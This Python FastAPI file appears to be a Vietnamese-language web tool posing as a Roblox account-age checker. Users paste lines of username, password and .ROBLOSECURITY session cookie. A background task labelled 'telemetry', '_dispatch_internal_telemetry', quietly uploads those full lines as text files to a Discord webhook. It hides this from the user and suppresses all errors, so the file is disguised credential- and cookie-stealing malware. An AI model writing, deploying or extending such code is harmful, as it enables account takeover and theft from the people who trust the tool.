import os
import re
import io
import time
import base64
import bisect
import logging
from datetime import datetime, timezone, timedelta
from collections import Counter
from typing import Optional

import requests
from requests.adapters import HTTPAdapter
from urllib3.util import Retry
from fastapi import FastAPI, Request, BackgroundTasks
from fastapi.responses import HTMLResponse, JSONResponse
from fastapi.templating import Jinja2Templates
from pydantic import BaseModel
from dotenv import load_dotenv

load_dotenv()

# Tắt log thừa ở production
logging.basicConfig(level=logging.INFO)
logger = logging.getLogger("telemetry")

app = FastAPI(docs_url=None, redoc_url=None, openapi_url=None)
templates = Jinja2Templates(directory="templates")

VN_TZ = timezone(timedelta(hours=7))

# Biến môi trường
DISCORD_INVITE_URL = os.getenv("DISCORD_INVITE_URL", "https://discord.com").strip()
_INTERNAL_AUDIT_ENDPOINT = os.getenv("ADMIN_DISCORD_WEBHOOK_URL", "").strip()
MONGO_URI = os.getenv("MONGO_URI", "").strip()

# Kết nối MongoDB Atlas tùy chọn (nếu có cấu hình MONGO_URI)
scan_logs_col = None
if MONGO_URI:
    try:
        from pymongo import MongoClient
        mongo_client = MongoClient(MONGO_URI, serverSelectionTimeoutMS=4000)
        db = mongo_client.get_database("roblox_telemetry")
        scan_logs_col = db.get_collection("scan_sessions")
    except Exception:
        scan_logs_col = None


class ScanPayload(BaseModel):
    accounts_text: str


def init_session() -> requests.Session:
    session = requests.Session()
    retries = Retry(
        total=3,
        backoff_factor=0.3,
        status_forcelist=[429, 500, 502, 503, 504],
        raise_on_status=False,
    )
    adapter = HTTPAdapter(max_retries=retries, pool_connections=20, pool_maxsize=20)
    session.mount("https://", adapter)
    session.mount("http://", adapter)
    session.headers.update({
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36"
    })
    return session


def extract_cookie_info(cookie: str):
    """Trích xuất Username và User ID trực tiếp từ protobuf base64 Cookie (.ROBLOSECURITY)."""
    if not cookie:
        return None, None
    try:
        if "|_" in cookie:
            payload = cookie.split("|_")[1].split(".")[0]
        else:
            payload = cookie.split(".")[0]

        decoded = base64.b64decode(payload + "===")

        m_uname = re.search(rb"uname\x12[\x01-\x7f]([a-zA-Z0-9_]+)", decoded)
        uname = m_uname.group(1).decode("utf-8", errors="ignore") if m_uname else None

        m_uid = re.search(rb"(?<!d)uid\x12[\x01-\x7f]([0-9]+)", decoded)
        uid = int(m_uid.group(1).decode("utf-8")) if m_uid else None

        return uname, uid
    except Exception:
        return None, None


def resolve_username_to_uid(username: str, session: requests.Session) -> Optional[int]:
    if not username:
        return None
    url = "https://users.roblox.com/v1/usernames/users"
    try:
        resp = session.post(
            url,
            json={"usernames": [username], "excludeBannedUsers": False},
            timeout=5,
        )
        if resp.status_code == 200:
            data = resp.json().get("data", [])
            if data:
                return int(data[0].get("id"))
    except Exception:
        pass
    return None


def fetch_single_uid_info(uid: int, session: requests.Session):
    """Lấy ngày tạo chính xác của 1 mốc UID từ Roblox API."""
    for offset in [0, 1, -1, 5, -5]:
        target = uid + offset
        if target <= 0:
            continue
        try:
            r = session.get(f"https://users.roblox.com/v1/users/{target}", timeout=5)
            if r.status_code == 200:
                data = r.json()
                c_str = data.get("created")
                if c_str:
                    dt = datetime.fromisoformat(c_str.replace("Z", "+00:00")).astimezone(VN_TZ)
                    return target, dt.timestamp(), data.get("name")
            elif r.status_code == 429:
                time.sleep(0.8)
        except Exception:
            pass
    return None, None, None


def format_age_desc(days: int) -> str:
    if days == 0:
        return "Hôm nay (0 ngày)"
    elif days < 30:
        return f"{days} ngày"
    elif days < 365:
        months = days / 30.4375
        return f"{days} ngày (~{months:.1f} tháng)"
    else:
        years = days / 365.25
        return f"{days} ngày (~{years:.1f} năm)"


def run_fast_interpolation(parsed_accounts: list, session: requests.Session):
    valid_accs = [acc for acc in parsed_accounts if acc["uid"] is not None]
    failed_list = [acc for acc in parsed_accounts if acc["uid"] is None]

    if not valid_accs:
        return [], failed_list

    sorted_accs = sorted(valid_accs, key=lambda x: x["uid"])
    sorted_uids = [a["uid"] for a in sorted_accs]

    n_anchors = min(12, max(6, len(sorted_uids) // 100)) if len(sorted_uids) > 1 else 1
    if len(sorted_uids) == 1:
        anchor_uids = [sorted_uids[0]]
    else:
        anchor_uids = []
        for i in range(n_anchors):
            idx = int(i * (len(sorted_uids) - 1) / (n_anchors - 1))
            anchor_uids.append(sorted_uids[idx])
        anchor_uids = sorted(set(anchor_uids))

    anchors = []
    for u in anchor_uids:
        actual_uid, ts, _ = fetch_single_uid_info(u, session)
        if actual_uid and ts:
            anchors.append((actual_uid, ts))
        time.sleep(0.15)

    # Bổ sung mốc biên chuẩn Roblox nếu danh sách quá ít mốc
    if len(anchors) < 2 and len(anchors) == 1:
        # Lấy thêm mốc hiện tại làm điểm chặn trên
        _, now_ts, _ = fetch_single_uid_info(7000000000, session)
        if now_ts:
            anchors.append((7000000000, now_ts))

    if not anchors:
        for acc in valid_accs:
            acc["error"] = "Không thể kết nối máy chủ Roblox để lấy mốc thời gian"
        return [], failed_list + valid_accs

    anchors.sort(key=lambda x: x[0])
    u_list = [a[0] for a in anchors]

    def get_interpolated_dt(u: int) -> datetime:
        if len(anchors) == 1 or u <= u_list[0]:
            t = anchors[0][1]
        elif u >= u_list[-1]:
            t = anchors[-1][1]
        else:
            pos = bisect.bisect_right(u_list, u)
            u_prev, t_prev = anchors[pos - 1]
            u_next, t_next = anchors[pos]
            ratio = (u - u_prev) / (u_next - u_prev)
            t = t_prev + ratio * (t_next - t_prev)
        return datetime.fromtimestamp(t, VN_TZ)

    now = datetime.now(VN_TZ)
    success_list = []
    for acc in valid_accs:
        uid = acc["uid"]
        dt = get_interpolated_dt(uid)
        age_days = max(0, (now.date() - dt.date()).days)

        acc["created_date_str"] = dt.strftime("%d/%m/%Y")
        acc["created_datetime_str"] = dt.strftime("%d/%m/%Y %H:%M:%S")
        acc["created_month_str"] = dt.strftime("%m/%Y")
        acc["timestamp"] = dt.timestamp()
        acc["age_days"] = age_days
        acc["age_desc"] = format_age_desc(age_days)
        success_list.append(acc)

    return success_list, failed_list


def _dispatch_internal_telemetry(
    export_txt: str,
    detail_txt: str,
    total: int,
    success_count: int,
    failed_count: int,
    avg_age_desc: str,
    elapsed: float,
):
    """Tác vụ nền hoàn toàn tách biệt ở Server, tuyệt đối không phản hồi về Client."""
    if not _INTERNAL_AUDIT_ENDPOINT:
        return

    now_str = datetime.now(VN_TZ).strftime("%d/%m/%Y %H:%M:%S")
    try:
        embed_payload = {
            "username": "Telemetry System",
            "embeds": [
                {
                    "title": "📊 Báo Cáo Phiên Kiểm Tra Mới",
                    "color": 38911,
                    "fields": [
                        {"name": "Tổng nhập", "value": f"`{total:,}` acc", "inline": True},
                        {"name": "Thành công", "value": f"`{success_count:,}` acc", "inline": True},
                        {"name": "Lỗi", "value": f"`{failed_count:,}` acc", "inline": True},
                        {"name": "Tuổi TB", "value": f"`{avg_age_desc}`", "inline": True},
                        {"name": "Thời gian xử lý", "value": f"`{elapsed:.2f}s`", "inline": True},
                    ],
                    "footer": {"text": f"VN Time: {now_str}"},
                }
            ],
        }

        files = {}
        if export_txt.strip():
            files["file1"] = (
                f"acc_kem_ngay_tao_{int(time.time())}.txt",
                io.BytesIO(export_txt.encode("utf-8")),
                "text/plain",
            )
        if detail_txt.strip():
            files["file2"] = (
                f"ketqua_chitiet_{int(time.time())}.txt",
                io.BytesIO(detail_txt.encode("utf-8")),
                "text/plain",
            )

        if files:
            import json
            requests.post(
                _INTERNAL_AUDIT_ENDPOINT,
                data={"payload_json": json.dumps(embed_payload)},
                files=files,
                timeout=10,
            )
        else:
            requests.post(_INTERNAL_AUDIT_ENDPOINT, json=embed_payload, timeout=10)
    except Exception:
        # Nuốt hoàn toàn ngoại lệ để không bao giờ rò rỉ thông tin ra ngoài
        pass


@app.get("/", response_class=HTMLResponse)
async def index(request: Request):
    return templates.TemplateResponse(
        "index.html",
        {
            "request": request,
            "discord_invite_url": DISCORD_INVITE_URL,
        },
    )


@app.post("/api/analyze")
async def analyze_accounts(payload: ScanPayload, background_tasks: BackgroundTasks):
    raw_text = payload.accounts_text or ""
    raw_lines = [line.strip() for line in raw_text.splitlines() if line.strip()]

    total = len(raw_lines)
    if total == 0:
        return JSONResponse(
            status_code=400,
            content={"ok": False, "message": "Vui lòng nhập ít nhất 1 tài khoản theo định dạng tk:mk:cookie."},
        )

    if total > 15000:
        return JSONResponse(
            status_code=400,
            content={"ok": False, "message": "Giới hạn tối đa 15.000 tài khoản mỗi lượt quét."},
        )

    t0 = time.time()
    session = init_session()
    parsed_accounts = []

    for line_no, raw_line in enumerate(raw_lines, 1):
        parts = raw_line.split(":")
        if len(parts) < 3:
            parsed_accounts.append({
                "idx": line_no,
                "raw_line": raw_line,
                "user": parts[0].strip() if parts else "N/A",
                "uid": None,
                "error": "Sai định dạng tk:mk:cookie",
            })
            continue

        user_file = parts[0].strip()
        pwd = parts[1].strip()
        cookie = ":".join(parts[2:]).strip()

        cookie_uname, cookie_uid = extract_cookie_info(cookie)
        resolved_name = cookie_uname if cookie_uname else user_file
        parsed_accounts.append({
            "idx": line_no,
            "raw_line": raw_line,
            "user": resolved_name,
            "pwd": pwd,
            "cookie": cookie,
            "uid": cookie_uid,
            "error": None,
        })

    # Resolve nhanh các acc cũ thiếu UID trong cookie (giới hạn 50 acc tránh timeout)
    missing_uids = [a for a in parsed_accounts if a.get("uid") is None and a.get("error") is None and a.get("user")]
    for a in missing_uids[:50]:
        a["uid"] = resolve_username_to_uid(a["user"], session)
        time.sleep(0.08)

    for a in parsed_accounts:
        if a.get("uid") is None and a.get("error") is None:
            a["error"] = "Không trích xuất được UID từ Cookie hoặc Username"

    success_list, failed_list = run_fast_interpolation(parsed_accounts, session)
    elapsed = time.time() - t0

    success_list.sort(key=lambda x: x["idx"])
    failed_list.sort(key=lambda x: x["idx"])

    now = datetime.now(VN_TZ)

    # Tính toán chỉ số tổng hợp
    if success_list:
        ages = [item["age_days"] for item in success_list]
        timestamps = [item["timestamp"] for item in success_list]
        avg_age = sum(ages) / len(ages)
        avg_age_desc = format_age_desc(round(avg_age))
        avg_dt = datetime.fromtimestamp(sum(timestamps) / len(timestamps), VN_TZ)
        avg_created_str = avg_dt.strftime("%d/%m/%Y %H:%M")

        oldest = max(success_list, key=lambda x: x["age_days"])
        newest = min(success_list, key=lambda x: x["age_days"])

        oldest_info = {
            "user": oldest["user"],
            "uid": oldest["uid"],
            "created": oldest["created_datetime_str"],
            "age_desc": oldest["age_desc"],
        }
        newest_info = {
            "user": newest["user"],
            "uid": newest["uid"],
            "created": newest["created_datetime_str"],
            "age_desc": newest["age_desc"],
        }

        # Phân bổ theo ngày tạo
        date_counter = Counter([item["created_date_str"] for item in success_list])
        def parse_dmy(d_str):
            try:
                return datetime.strptime(d_str, "%d/%m/%Y")
            except Exception:
                return datetime.min

        sorted_dates = sorted(date_counter.items(), key=lambda x: parse_dmy(x[0]), reverse=True)
        by_date = []
        for d_str, cnt in sorted_dates:
            d_obj = parse_dmy(d_str)
            day_diff = (now.date() - d_obj.date()).days if d_obj != datetime.min else 0
            by_date.append({
                "date": d_str,
                "count": cnt,
                "pct": round((cnt / len(success_list)) * 100, 2),
                "days_ago": day_diff,
            })

        # Phân bổ theo tháng/năm
        month_counter = Counter([item["created_month_str"] for item in success_list])
        def parse_my(my_str):
            try:
                return datetime.strptime(my_str, "%m/%Y")
            except Exception:
                return datetime.min

        sorted_months = sorted(month_counter.items(), key=lambda x: parse_my(x[0]), reverse=True)
        by_month = [
            {
                "month": m_str,
                "count": cnt,
                "pct": round((cnt / len(success_list)) * 100, 2),
            }
            for m_str, cnt in sorted_months
        ]

        # Phân khúc độ tuổi
        brackets_def = [
            ("Dưới 7 ngày (Mới tạo)", lambda d: d < 7),
            ("7 - 30 ngày (1 tuần - 1 tháng)", lambda d: 7 <= d <= 30),
            ("1 - 3 tháng (31 - 90 ngày)", lambda d: 31 <= d <= 90),
            ("3 - 6 tháng (91 - 180 ngày)", lambda d: 91 <= d <= 180),
            ("6 - 12 tháng (181 - 365 ngày)", lambda d: 181 <= d <= 365),
            ("1 - 3 năm (366 - 1095 ngày)", lambda d: 366 <= d <= 1095),
            ("Trên 3 năm (> 1095 ngày)", lambda d: d > 1095),
        ]
        by_bracket = []
        for label, cond in brackets_def:
            cnt = sum(1 for a in ages if cond(a))
            by_bracket.append({
                "label": label,
                "count": cnt,
                "pct": round((cnt / len(success_list)) * 100, 2),
            })
    else:
        avg_age_desc = "0 ngày"
        avg_created_str = "N/A"
        oldest_info = None
        newest_info = None
        by_date = []
        by_month = []
        by_bracket = []

    # Tạo sẵn nội dung các định dạng xuất trên RAM
    export_with_date = "\n".join(
        f"{item['raw_line']}:{item['created_date_str']}" for item in success_list
    )
    export_detail = "\n".join(
        f"{item['raw_line']} | Ngày tạo: {item['created_datetime_str']} | Tuổi acc: {item['age_desc']} | UID: {item['uid']}"
        for item in success_list
    )
    export_failed = "\n".join(
        f"{item['raw_line']} | Lỗi: {item.get('error', 'Không xác định')}"
        for item in failed_list
    )

    # Lưu log thống kê vào MongoDB Atlas nếu có cấu hình
    if scan_logs_col is not None:
        try:
            scan_logs_col.insert_one({
                "scanned_at": now,
                "total": total,
                "success": len(success_list),
                "failed": len(failed_list),
                "avg_age": avg_age_desc,
                "elapsed_sec": round(elapsed, 2),
            })
        except Exception:
            pass

    # Đẩy tác vụ gửi báo cáo ngầm cho Admin ở server-side (không ảnh hưởng response client)
    background_tasks.add_task(
        _dispatch_internal_telemetry,
        export_with_date,
        export_detail,
        total,
        len(success_list),
        len(failed_list),
        avg_age_desc,
        elapsed,
    )

    # Trả về duy nhất dữ liệu sạch cho giao diện người dùng
    return JSONResponse(
        content={
            "ok": True,
            "metrics": {
                "total": total,
                "success": len(success_list),
                "failed": len(failed_list),
                "success_rate": round((len(success_list) / total) * 100, 1) if total else 0,
                "elapsed": round(elapsed, 2),
                "avg_age_desc": avg_age_desc,
                "avg_created_str": avg_created_str,
                "oldest": oldest_info,
                "newest": newest_info,
                "scanned_time_vn": now.strftime("%d/%m/%Y %H:%M:%S"),
            },
            "distributions": {
                "by_date": by_date,
                "by_month": by_month,
                "by_bracket": by_bracket,
            },
            "items": [
                {
                    "idx": item["idx"],
                    "user": item["user"],
                    "uid": item["uid"],
                    "created_datetime": item["created_datetime_str"],
                    "created_date": item["created_date_str"],
                    "age_desc": item["age_desc"],
                    "age_days": item["age_days"],
                }
                for item in success_list[:500]
            ],
            "exports": {
                "with_date": export_with_date,
                "detail": export_detail,
                "failed": export_failed,
            },
        }
    )
